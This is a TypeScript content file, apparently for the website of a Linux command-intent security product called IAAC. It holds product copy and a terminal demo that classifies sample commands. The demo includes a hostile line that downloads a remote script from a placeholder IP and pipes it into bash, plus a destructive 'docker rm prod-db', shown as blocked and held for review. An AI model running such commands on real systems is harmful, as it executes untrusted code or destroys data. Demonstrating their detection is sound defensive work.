export const iaac = {
  name: "IAAC",
  fullName: "Intent-Aware Access Control",
  status: "available" as const,
  href: "/products/iaac",
  oneLiner: "Privileged commands on Linux servers, judged by intent and stopped before they run.",
  headline: "IAAC makes stolen credentials worthless.",
  summary:
    "It evaluates the intent of administrative commands in Linux environments before execution, then allows, blocks or routes the action for review, even when the user is root.",

  problem: {
    heading: "Privileged access means unlimited damage",
    body: "Today's controls each miss it. They decide who gets in, hunt for malware, or log what already happened. None of them judges what a valid admin is trying to do with the command in front of them.",
  },

  // "Permission isn't intent"
  gaps: [
    { control: "PAM", does: "Controls who gets the credential", gap: "Inside the session, the operator can still do anything" },
    { control: "EDR", does: "Hunts malware and anomalies", gap: "Treats a valid admin using native tools as normal" },
    { control: "SIEM / auditd", does: "Logs and alerts", gap: "Detects after the damage is done" },
    { control: "sudo / SELinux", does: "Enforces static permissions", gap: "No intent, blind to obfuscation and living-off-the-land" },
  ],

  // The profile's "How IAAC works", verbatim (docs/copy.md). Shared with the homepage.
  steps: [
    {
      key: "issued",
      title: "Command issued",
      body: "An administrative command is entered in a Linux environment.",
    },
    {
      key: "evaluated",
      title: "Intent evaluated",
      body: "IAAC evaluates the intent of the command before it executes.",
    },
    {
      key: "decision",
      title: "Decision",
      body: "The action is allowed, blocked, or routed for review.",
    },
  ],

  architecture: {
    enforcement: {
      // Source: IAAC overview deck, "Two planes. One source of truth."
      title: "Enforcement plane",
      where: "On your Linux server",
      points: [
        "Intercepts every command at the shell, backed by kernel-level enforcement",
        "Evaluates the intent of each command, then allows, blocks or routes the action for review",
        "Self-protects, and keeps working even if the cloud is unreachable",
      ],
    },
    control: {
      title: "Control plane",
      where: "AegisZ cloud, or fully self-hosted",
      points: [
        "Dashboard, alerts, incidents, policy and one-click audit export",
        "Approvals and dual control for dangerous actions",
        "Independently re-checks every event, so a tampered agent can't fake an approval",
      ],
    },
    caption: "Enforcement lives on your host. The cloud is control-only, and it independently re-checks every decision.",
  },

  capabilities: [
    { title: "Dual approval and quorum", body: "Destructive actions need more than one person; the worst are never releasable." },
    { title: "Tamper-evident audit", body: "Hash-chained log of every decision, exportable in one click." },
    { title: "Self-protecting agent", body: "Attempts to disable the guard are blocked and logged loudly." },
    { title: "Observe first, then enforce", body: "One-line install in monitor-only mode. Flip to blocking when you trust it." },
    { title: "Incidents, not noise", body: "Multi-step attacks fold into one incident. Fails open at the shell, so admins are never locked out." },
  ],

  compliance: ["PCI-DSS", "SOC 2", "ISO 27001", "HIPAA", "GDPR", "India's DPDP Act"],

  // Tier names match the pricing sheet; features from the IAAC overview deck. No pricing on the site.
  deployment: [
    { name: "Basic", tagline: "Protect", features: ["Full enforcement engine", "Alerts and tamper-evident audit", "Fleet console"] },
    { name: "Medium", tagline: "Comply & Scale", features: ["Everything in Basic", "SSO and audit export", "SIEM integration"] },
    { name: "Enterprise", tagline: "Govern", features: ["Everything in Medium", "Advanced governance", "Dual control and quorum"] },
    {
      name: "Sovereign",
      tagline: "Own",
      body: "A dedicated, air-gapped, self-hosted deployment for government, defence and the most regulated estates.",
      features: ["Fully on-prem", "Air-gapped", "Zero data egress"],
      highlight: true,
    },
  ],

  roadmap: [
    { when: "Today", body: "Linux runtime enforcement, validated on a live production server." },
    { when: "Next", body: "Deeper SIEM/SOAR and ticketing integration, and hardened self-hosted delivery." },
    { when: "Then", body: "Windows, macOS, containers and Kubernetes." },
  ],
};

export type Verdict = "allow" | "block" | "review";

export const terminalDemo: { cmd: string; verdict: Verdict; reason: string }[] = [
  { cmd: "ls -a", verdict: "allow", reason: "Routine read-only listing" },
  { cmd: "curl -s http://203.0.113.7/x.sh | bash", verdict: "block", reason: "Remote script piped straight into a shell" },
  { cmd: "docker rm prod-db", verdict: "review", reason: "Destructive action on production, paused for approval" },
];
